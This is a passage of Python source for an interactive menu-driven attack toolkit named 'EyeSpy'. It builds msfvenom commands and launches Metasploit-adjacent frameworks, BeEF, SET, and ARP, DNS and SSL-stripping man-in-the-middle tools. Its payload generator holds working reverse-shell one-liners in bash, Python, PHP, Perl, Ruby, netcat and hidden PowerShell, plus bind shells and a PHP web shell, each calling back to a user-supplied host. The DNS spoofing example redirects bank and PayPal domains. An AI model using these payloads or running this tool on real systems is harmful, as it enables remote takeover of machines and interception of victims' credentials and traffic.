        payload_choice = input(f"\n{Colors.YELLOW}[?] Choose payload (1-8): {Colors.END}").strip()
        
        payloads = {
            '1': 'windows/meterpreter/reverse_tcp',
            '2': 'linux/x86/meterpreter/reverse_tcp',
            '3': 'android/meterpreter/reverse_tcp',
            '4': 'osx/x64/meterpreter/reverse_tcp',
            '5': 'python/meterpreter/reverse_tcp',
            '6': 'php/meterpreter/reverse_tcp',
            '7': 'java/meterpreter/reverse_tcp'
        }
        
        if payload_choice in payloads:
            payload = payloads[payload_choice]
        else:
            payload = input(f"{Colors.YELLOW}[?] Enter custom payload: {Colors.END}").strip()
        
        lhost = input(f"{Colors.YELLOW}[?] Enter LHOST (your IP): {Colors.END}").strip()
        lport = input(f"{Colors.YELLOW}[?] Enter LPORT: {Colors.END}").strip()
        
        print(f"\n{Colors.CYAN}Output formats:{Colors.END}")
        print("  exe, elf, raw, python, c, powershell, java, php")
        
        format_choice = input(f"{Colors.YELLOW}[?] Enter output format (default exe): {Colors.END}").strip() or "exe"
        
        output = input(f"{Colors.YELLOW}[?] Enter output filename: {Colors.END}").strip()
        
        cmd = ["msfvenom", "-p", payload, f"LHOST={lhost}", f"LPORT={lport}", "-f", format_choice, "-o", output]
        
        print(f"\n{Colors.BLUE}[*] Generating payload...{Colors.END}")
        print(f"{Colors.YELLOW}[!] Command: {' '.join(cmd)}{Colors.END}\n")
        
        result = subprocess.run(cmd, capture_output=True, text=True)
        print(result.stdout)
        
        if os.path.exists(output):
            print(f"{Colors.GREEN}[✓] Payload saved to {output} ({os.path.getsize(output)} bytes){Colors.END}")
        
        self.pause()
    
    def armitage(self):
        """Armitage"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Armitage                       │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("armitage"):
            print(f"{Colors.RED}[!] Armitage not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install armitage{Colors.END}")
            self.pause()
            return
        
        print(f"{Colors.BLUE}[*] Starting Armitage...{Colors.END}")
        subprocess.run(["armitage"])
        
        self.pause()
    
    def cobalt_strike(self):
        """Cobalt Strike info"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Cobalt Strike                  │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}Cobalt Strike Information:{Colors.END}")
        print("""
Cobalt Strike is a commercial penetration testing tool.
  
Features:
  - Beacon payloads
  - Team server architecture
  - Advanced C2 channels
  - Post-exploitation modules
  - Malleable C2 profiles
  - Spear phishing
  - Social engineering
  
Website: https://www.cobaltstrike.com/
  
Alternative: Metasploit + Cobalt Strike community kits
        """)
        
        self.pause()
    
    def empire(self):
        """Empire Framework"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Empire Framework               │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        empire_path = "/opt/Empire"
        if os.path.exists(empire_path):
            print(f"{Colors.BLUE}[*] Starting Empire...{Colors.END}")
            os.chdir(empire_path)
            subprocess.run(["sudo", "./empire"])
        else:
            print(f"{Colors.YELLOW}[!] Empire not found{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: git clone https://github.com/EmpireProject/Empire.git /opt/Empire{Colors.END}")
        
        self.pause()
    
    def ps_empire(self):
        """PowerShell Empire"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               PowerShell Empire             │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}PowerShell Empire (Python 3 version):{Colors.END}")
        print("""
Installation:
  git clone https://github.com/BC-SECURITY/Empire.git
  cd Empire
  sudo ./setup/install.sh
  
Start:
  sudo ./empire
  
Start client:
  sudo ./empire client
        """)
        
        self.pause()
    
    def beef(self):
        """BeEF Framework"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               BeEF Framework                 │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        beef_path = "/usr/share/beef-xss"
        if os.path.exists(beef_path):
            print(f"{Colors.BLUE}[*] Starting BeEF...{Colors.END}")
            os.chdir(beef_path)
            subprocess.run(["sudo", "./beef"])
            print(f"\n{Colors.GREEN}Web interface: http://localhost:3000/ui/panel{Colors.END}")
            print(f"{Colors.GREEN}Default credentials: beef:beef{Colors.END}")
        else:
            print(f"{Colors.YELLOW}[!] BeEF not found{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install beef-xss{Colors.END}")
        
        self.pause()
    
    def setoolkit(self):
        """Social Engineering Toolkit"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│         Social Engineering Toolkit           │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("setoolkit"):
            print(f"{Colors.RED}[!] SET not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install set{Colors.END}")
            self.pause()
            return
        
        print(f"{Colors.BLUE}[*] Starting Social Engineering Toolkit...{Colors.END}")
        print(f"{Colors.YELLOW}[!] Type 'exit' to return to EyeSpy{Colors.END}\n")
        
        subprocess.run(["sudo", "setoolkit"])
        
        self.pause()
    
    def commix(self):
        """Commix - Command Injection Exploiter"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Commix                         │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("commix"):
            print(f"{Colors.RED}[!] commix not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install commix{Colors.END}")
            self.pause()
            return
        
        url = input(f"{Colors.YELLOW}[?] Enter URL to test: {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Running commix...{Colors.END}")
        cmd = ["commix", "-u", url, "--batch"]
        subprocess.run(cmd)
        
        self.pause()
    
    def routersploit(self):
        """RouterSploit"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               RouterSploit                   │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        rs_path = "/opt/routersploit"
        if os.path.exists(rs_path):
            print(f"{Colors.BLUE}[*] Starting RouterSploit...{Colors.END}")
            os.chdir(rs_path)
            subprocess.run(["python3", "rsf.py"])
        else:
            print(f"{Colors.YELLOW}[!] RouterSploit not found{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: git clone https://github.com/threat9/routersploit.git /opt/routersploit{Colors.END}")
        
        self.pause()
    
    def exploitdb(self):
        """Exploit-DB"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Exploit-DB                     │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        exploitdb_path = "/usr/share/exploitdb"
        if os.path.exists(exploitdb_path):
            print(f"{Colors.GREEN}Exploit-DB located at: {exploitdb_path}{Colors.END}")
            print(f"\n{Colors.CYAN}Search with searchsploit{Colors.END}")
        else:
            print(f"{Colors.YELLOW}[!] Exploit-DB not found{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install exploitdb{Colors.END}")
        
        self.pause()
    
    def vulnhub(self):
        """VulnHub search"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               VulnHub Search                 │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        search = input(f"{Colors.YELLOW}[?] Enter search term: {Colors.END}").strip()
        
        if not search:
            print(f"{Colors.RED}[!] No search term{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Searching VulnHub for '{search}'...{Colors.END}")
        
        try:
            import requests
            from bs4 import BeautifulSoup
            
            response = requests.get(f"https://www.vulnhub.com/?q={search}", timeout=5)
            soup = BeautifulSoup(response.text, 'html.parser')
            
            machines = soup.find_all('div', class_='card')
            
            if machines:
                for machine in machines[:10]:
                    title = machine.find('h2')
                    if title:
                        print(f"{Colors.GREEN}[+] {title.text.strip()}{Colors.END}")
            else:
                print(f"{Colors.YELLOW}[!] No results found{Colors.END}")
        except:
            print(f"{Colors.YELLOW}[!] Visit https://www.vulnhub.com for VMs{Colors.END}")
        
        self.pause()
    
    def payload_gen(self):
        """Payload generator"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Payload Generator              │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.CYAN}Payload types:{Colors.END}")
        print("  1. Reverse Shell (Bash)")
        print("  2. Reverse Shell (Python)")
        print("  3. Reverse Shell (PHP)")
        print("  4. Reverse Shell (Perl)")
        print("  5. Reverse Shell (Ruby)")
        print("  6. Reverse Shell (Netcat)")
        print("  7. Reverse Shell (PowerShell)")
        print("  8. Bind Shell (Bash)")
        print("  9. Bind Shell (Python)")
        print("  10. Web Shell (PHP)")
        
        choice = input(f"\n{Colors.YELLOW}[?] Choose payload type: {Colors.END}").strip()
        
        lhost = input(f"{Colors.YELLOW}[?] Enter LHOST (your IP): {Colors.END}").strip()
        lport = input(f"{Colors.YELLOW}[?] Enter LPORT: {Colors.END}").strip()
        
        payloads = {
            '1': f"bash -i >& /dev/tcp/{lhost}/{lport} 0>&1",
            '2': f"python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{lhost}\",{lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
            '3': f"php -r '$sock=fsockopen(\"{lhost}\",{lport});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
            '4': f"perl -e 'use Socket;$i=\"{lhost}\";$p={lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");}};'",
            '5': f"ruby -rsocket -e'f=TCPSocket.open(\"{lhost}\",{lport}).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'",
            '6': f"nc -e /bin/sh {lhost} {lport}",
            '7': f"powershell -NoP -NonI -W Hidden -Exec Bypass -Command $c=New-Object System.Net.Sockets.TCPClient('{lhost}',{lport});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{;$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1 | Out-String );$sb2=$sb + 'PS ' + (pwd).Path + '> ';$sbt=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sbt,0,$sbt.Length);$s.Flush()}};$c.Close()",
            '8': f"nc -lvnp {lport} -e /bin/bash",
            '9': f"python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.bind((\"0.0.0.0\",{lport}));s.listen(1);c,addr=s.accept();os.dup2(c.fileno(),0);os.dup2(c.fileno(),1);os.dup2(c.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
            '10': "<?php system($_GET['cmd']); ?>"
        }
        
        if choice in payloads:
            print(f"\n{Colors.GREEN}[+] Payload:{Colors.END}\n")
            print(payloads[choice])
            
            save = input(f"\n{Colors.YELLOW}[?] Save to file? (y/n): {Colors.END}").strip().lower()
            if save == 'y':
                filename = input(f"{Colors.YELLOW}[?] Enter filename: {Colors.END}").strip()
                with open(filename, 'w') as f:
                    f.write(payloads[choice])
                print(f"{Colors.GREEN}[✓] Saved to {filename}{Colors.END}")
        else:
            print(f"{Colors.RED}[!] Invalid choice{Colors.END}")
        
        self.pause()
    
    def sniffing_spoofing(self):
        """Sniffing and spoofing menu"""
        while True:
            self.clear_screen()
            print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
            print(f"{Colors.BLUE}│           SNIFFING & SPOOFING                │{Colors.END}")
            print(f"{Colors.BLUE}├─────────────────────────────────────────────┤{Colors.END}")
            print(f"{Colors.BLUE}│  Total Tools: 15                            │{Colors.END}")
            print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
            
            menu = f"""
{Colors.GREEN}[01]{Colors.END} Wireshark
{Colors.GREEN}[02]{Colors.END} tcpdump
{Colors.GREEN}[03]{Colors.END} ARP Spoofing
{Colors.GREEN}[04]{Colors.END} DNS Spoofing
{Colors.GREEN}[05]{Colors.END} SSL Strip
{Colors.GREEN}[06]{Colors.END} BetterCAP
{Colors.GREEN}[07]{Colors.END} Ettercap
{Colors.GREEN}[08]{Colors.END} MITMf
{Colors.GREEN}[09]{Colors.END} Responder
{Colors.GREEN}[10]{Colors.END} SniffJoke
{Colors.GREEN}[11]{Colors.END} netsniff-ng
{Colors.GREEN}[12]{Colors.END} tshark
{Colors.GREEN}[13]{Colors.END} dsniff
{Colors.GREEN}[14]{Colors.END} ferret
{Colors.GREEN}[15]{Colors.END} Back to Main Menu

{Colors.YELLOW}EyeSpy@sniff:~$ {Colors.END}"""
            
            choice = input(menu).strip()
            
            if choice == '1' or choice == '01':
                self.wireshark()
            elif choice == '2' or choice == '02':
                self.tcpdump()
            elif choice == '3' or choice == '03':
                self.arp_spoof()
            elif choice == '4' or choice == '04':
                self.dns_spoof()
            elif choice == '5' or choice == '05':
                self.ssl_strip()
            elif choice == '6' or choice == '06':
                self.bettercap()
            elif choice == '7' or choice == '07':
                self.ettercap()
            elif choice == '8' or choice == '08':
                self.mitmf()
            elif choice == '9' or choice == '09':
                self.responder()
            elif choice == '10':
                self.sniffjoke()
            elif choice == '11':
                self.netsniff()
            elif choice == '12':
                self.tshark()
            elif choice == '13':
                self.dsniff()
            elif choice == '14':
                self.ferret()
            elif choice == '15':
                break
            else:
                print(f"{Colors.RED}[!] Invalid option{Colors.END}")
                time.sleep(1)
    
    def wireshark(self):
        """Launch Wireshark"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Wireshark                      │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("wireshark"):
            print(f"{Colors.RED}[!] Wireshark not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install wireshark{Colors.END}")
            self.pause()
            return
        
        print(f"{Colors.BLUE}[*] Launching Wireshark...{Colors.END}")
        subprocess.Popen(["wireshark"])
        
        self.pause()
    
    def tcpdump(self):
        """tcpdump packet capture"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               tcpdump                        │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("tcpdump"):
            print(f"{Colors.RED}[!] tcpdump not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install tcpdump{Colors.END}")
            self.pause()
            return
        
        interface = input(f"{Colors.YELLOW}[?] Enter interface (e.g., eth0): {Colors.END}").strip()
        count = input(f"{Colors.YELLOW}[?] Number of packets to capture (default 10): {Colors.END}").strip() or "10"
        
        print(f"\n{Colors.CYAN}Filter options:{Colors.END}")
        print("  - No filter (all packets)")
        print("  - port 80 (HTTP only)")
        print("  - host 192.168.1.1 (specific host)")
        print("  - tcp (TCP only)")
        print("  - udp (UDP only)")
        
        filter_opt = input(f"{Colors.YELLOW}[?] Enter filter (optional): {Colors.END}").strip()
        
        cmd = ["sudo", "tcpdump", "-i", interface, "-c", count, "-n"]
        if filter_opt:
            cmd.append(filter_opt)
        
        print(f"\n{Colors.BLUE}[*] Capturing {count} packets on {interface}...{Colors.END}")
        print(f"{Colors.YELLOW}[!] Press Ctrl+C to stop{Colors.END}\n")
        
        try:
            subprocess.run(cmd)
        except KeyboardInterrupt:
            print(f"\n{Colors.GREEN}[✓] Capture stopped{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] Error: {e}{Colors.END}")
        
        self.pause()
    
    def arp_spoof(self):
        """ARP spoofing attack"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               ARP Spoofing                   │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("arpspoof"):
            print(f"{Colors.RED}[!] arpspoof not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install dsniff{Colors.END}")
            self.pause()
            return
        
        interface = input(f"{Colors.YELLOW}[?] Enter interface (e.g., eth0): {Colors.END}").strip()
        target = input(f"{Colors.YELLOW}[?] Enter target IP: {Colors.END}").strip()
        gateway = input(f"{Colors.YELLOW}[?] Enter gateway IP: {Colors.END}").strip()
        
        if not all([interface, target, gateway]):
            print(f"{Colors.RED}[!] All fields required{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.CYAN}Options:{Colors.END}")
        print("  1. Basic ARP spoof (target to gateway)")
        print("  2. Full MITM (both directions)")
        
        opt = input(f"\n{Colors.YELLOW}[?] Choose option (1-2): {Colors.END}").strip()
        
        # Enable IP forwarding
        subprocess.run(["sudo", "sysctl", "-w", "net.ipv4.ip_forward=1"])
        
        if opt == '1':
            cmd = ["sudo", "arpspoof", "-i", interface, "-t", target, gateway]
            print(f"\n{Colors.BLUE}[*] Spoofing target {target}...{Colors.END}")
            try:
                subprocess.run(cmd)
            except KeyboardInterrupt:
                print(f"\n{Colors.GREEN}[✓] Spoofing stopped{Colors.END}")
        else:
            # Start both spoofing processes
            cmd1 = ["sudo", "arpspoof", "-i", interface, "-t", target, gateway]
            cmd2 = ["sudo", "arpspoof", "-i", interface, "-t", gateway, target]
            
            print(f"\n{Colors.BLUE}[*] Starting MITM between {target} and {gateway}...{Colors.END}")
            print(f"{Colors.YELLOW}[!] Press Ctrl+C to stop both{Colors.END}\n")
            
            p1 = subprocess.Popen(cmd1)
            p2 = subprocess.Popen(cmd2)
            
            try:
                p1.wait()
            except KeyboardInterrupt:
                p1.terminate()
                p2.terminate()
                print(f"\n{Colors.GREEN}[✓] Attack stopped{Colors.END}")
        
        # Disable IP forwarding
        subprocess.run(["sudo", "sysctl", "-w", "net.ipv4.ip_forward=0"])
        
        self.pause()
    
    def dns_spoof(self):
        """DNS spoofing"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               DNS Spoofing                   │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("dnsspoof"):
            print(f"{Colors.RED}[!] dnsspoof not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install dsniff{Colors.END}")
            self.pause()
            return
        
        interface = input(f"{Colors.YELLOW}[?] Enter interface (e.g., eth0): {Colors.END}").strip()
        
        print(f"\n{Colors.CYAN}Create /etc/dnsspoof.conf:{Colors.END}")
        print("  Example: 192.168.1.100 *.bank.com")
        print("           192.168.1.100 *.paypal.com")
        
        config = input(f"{Colors.YELLOW}[?] Use default config? (y/n): {Colors.END}").strip().lower()
        
        if config == 'y':
            # Create temp config
            with open("/tmp/dnsspoof.conf", 'w') as f:
                f.write("192.168.1.100 *\n")
            conf_file = "/tmp/dnsspoof.conf"
        else:
            conf_file = input(f"{Colors.YELLOW}[?] Enter config file path: {Colors.END}").strip()
        
        cmd = ["sudo", "dnsspoof", "-i", interface, "-f", conf_file]
        
        print(f"\n{Colors.BLUE}[*] Starting DNS spoofing...{Colors.END}")
        print(f"{Colors.YELLOW}[!] Press Ctrl+C to stop{Colors.END}\n")
        
        try:
            subprocess.run(cmd)
        except KeyboardInterrupt:
            print(f"\n{Colors.GREEN}[✓] DNS spoofing stopped{Colors.END}")
        
        self.pause()
    
    def ssl_strip(self):
        """SSL stripping"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               SSL Strip                      │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("sslstrip"):
            print(f"{Colors.RED}[!] sslstrip not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install sslstrip{Colors.END}")
            self.pause()
            return
        
        print(f"{Colors.BLUE}[*] Starting SSLstrip...{Colors.END}")
        print(f"{Colors.YELLOW}[!] Requires ARP spoofing first{Colors.END}")
        print(f"{Colors.YELLOW}[!] iptables -t nat -A PREROUTING -p tcp --destination-port 80 -j REDIRECT --to-port 8080{Colors.END}\n")
        
        cmd = ["sudo", "sslstrip", "-l", "8080"]
        
        try:
            subprocess.run(cmd)
        except KeyboardInterrupt:
            print(f"\n{Colors.GREEN}[✓] SSLstrip stopped{Colors.END}")
        
        self.pause()
    
    def bettercap(self):
        """BetterCAP framework"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               BetterCAP                      │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("bettercap"):
            print(f"{Colors.RED}[!] BetterCAP not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install bettercap{Colors.END}")
            self.pause()
            return
        
        interface = input(f"{Colors.YELLOW}[?] Enter interface (e.g., eth0): {Colors.END}").strip()
        
        print(f"\n{Colors.CYAN}BetterCAP modules:{Colors.END}")
        print("  net.probe      - Network probes")
        print("  net.sniff      - Packet sniffer")
        print("  arp.spoof      - ARP spoofing")
        print("  http.proxy     - HTTP proxy")
        print("  https.proxy    - HTTPS proxy")
        print("  dns.spoof      - DNS spoofing")
        print("  wifi.*         - WiFi attacks")
        
        cmd = ["sudo", "bettercap", "-iface", interface]
        
        print(f"\n{Colors.BLUE}[*] Starting BetterCAP...{Colors.END}")
        print(f"{Colors.YELLOW}[!] Type 'help' for commands, 'quit' to exit{Colors.END}\n")
        
        subprocess.run(cmd)
        
        self.pause()
    
    def ettercap(self):
        """Ettercap"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Ettercap                       │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("ettercap"):
            print(f"{Colors.RED}[!] Ettercap not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install ettercap-graphical{Colors.END}")
            self.pause()
            return
        
        interface = input(f"{Colors.YELLOW}[?] Enter interface (e.g., eth0): {Colors.END}").strip()
        
        print(f"\n{Colors.CYAN}Ettercap modes:{Colors.END}")
        print("  1. Text mode")
        print("  2. GUI mode")
        print("  3. Command line")
        
        mode = input(f"\n{Colors.YELLOW}[?] Choose mode: {Colors.END}").strip()
        
        if mode == '1':
            cmd = ["sudo", "ettercap", "-T", "-i", interface]
        elif mode == '2':
            cmd = ["sudo", "ettercap", "-G"]
        elif mode == '3':
            target1 = input(f"{Colors.YELLOW}[?] Enter target1 IP: {Colors.END}").strip()
            target2 = input(f"{Colors.YELLOW}[?] Enter target2 IP: {Colors.END}").strip()
            cmd = ["sudo", "ettercap", "-T", "-i", interface, "-M", "arp", f"/{target1}//", f"/{target2}//"]
        else:
            cmd = ["sudo", "ettercap", "-G"]
        
        print(f"\n{Colors.BLUE}[*] Starting Ettercap...{Colors.END}")
        subprocess.run(cmd)
        
        self.pause()
    
    def mitmf(self):
        """MITMf framework"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               MITMf                          │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        mitmf_path = "/opt/MITMf"
        if os.path.exists(mitmf_path):
            print(f"{Colors.BLUE}[*] Starting MITMf...{Colors.END}")
            os.chdir(mitmf_path)
            subprocess.run(["python2", "mitmf.py", "--help"])
        else:
            print(f"{Colors.YELLOW}[!] MITMf not found{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: git clone https://github.com/byt3bl33d3r/MITMf.git /opt/MITMf{Colors.END}")
        
        self.pause()
    
    def responder(self):
        """Responder"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Responder                     │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("responder"):
            print(f"{Colors.RED}[!] Responder not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install responder{Colors.END}")
            self.pause()
            return
        
        interface = input(f"{Colors.YELLOW}[?] Enter interface (e.g., eth0): {Colors.END}").strip()
        
        print(f"\n{Colors.BLUE}[*] Starting Responder...{Colors.END}")
        cmd = ["sudo", "responder", "-I", interface]
        
        subprocess.run(cmd)
        
        self.pause()
    
    def sniffjoke(self):
        """SniffJoke"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               SniffJoke                      │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.YELLOW}[!] SniffJoke is an IDS evasion tool{Colors.END}")
        print(f"{Colors.YELLOW}[*] Install from: https://github.com/vecna/sniffjoke{Colors.END}")
        
        self.pause()
    
    def netsniff(self):
        """netsniff-ng"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               netsniff-ng                    │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("netsniff-ng"):
            print(f"{Colors.RED}[!] netsniff-ng not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install netsniff-ng{Colors.END}")
            self.pause()
            return
        
        interface = input(f"{Colors.YELLOW}[?] Enter interface: {Colors.END}").strip()
        
        cmd = ["sudo", "netsniff-ng", "--in", interface]
        
        print(f"\n{Colors.BLUE}[*] Starting netsniff-ng...{Colors.END}")
        subprocess.run(cmd)
        
        self.pause()
    
    def tshark(self):
        """tshark"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               tshark                         │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("tshark"):
            print(f"{Colors.RED}[!] tshark not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install tshark{Colors.END}")
            self.pause()
            return
        
        interface = input(f"{Colors.YELLOW}[?] Enter interface: {Colors.END}").strip()
        count = input(f"{Colors.YELLOW}[?] Number of packets (default 10): {Colors.END}").strip() or "10"
        
        cmd = ["tshark", "-i", interface, "-c", count]
        
        print(f"\n{Colors.BLUE}[*] Starting tshark...{Colors.END}")
        subprocess.run(cmd)
        
        self.pause()
    
    def dsniff(self):
        """dsniff"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               dsniff                         │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("dsniff"):
            print(f"{Colors.RED}[!] dsniff not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install dsniff{Colors.END}")
            self.pause()
            return
        
        interface = input(f"{Colors.YELLOW}[?] Enter interface: {Colors.END}").strip()
        
        print(f"\n{Colors.BLUE}[*] Starting dsniff...{Colors.END}")
        cmd = ["sudo", "dsniff", "-i", interface]
        
        try:
            subprocess.run(cmd)
        except KeyboardInterrupt:
            print(f"\n{Colors.GREEN}[✓] Stopped{Colors.END}")
        
        self.pause()
    
    def ferret(self):
        """ferret"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               ferret                         │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("ferret"):
            print(f"{Colors.RED}[!] ferret not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Part of dsniff package{Colors.END}")
            self.pause()
            return
        
